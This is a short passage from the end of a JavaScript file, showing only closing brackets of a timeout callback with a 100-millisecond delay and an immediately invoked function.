        }, 100);
      });

    })();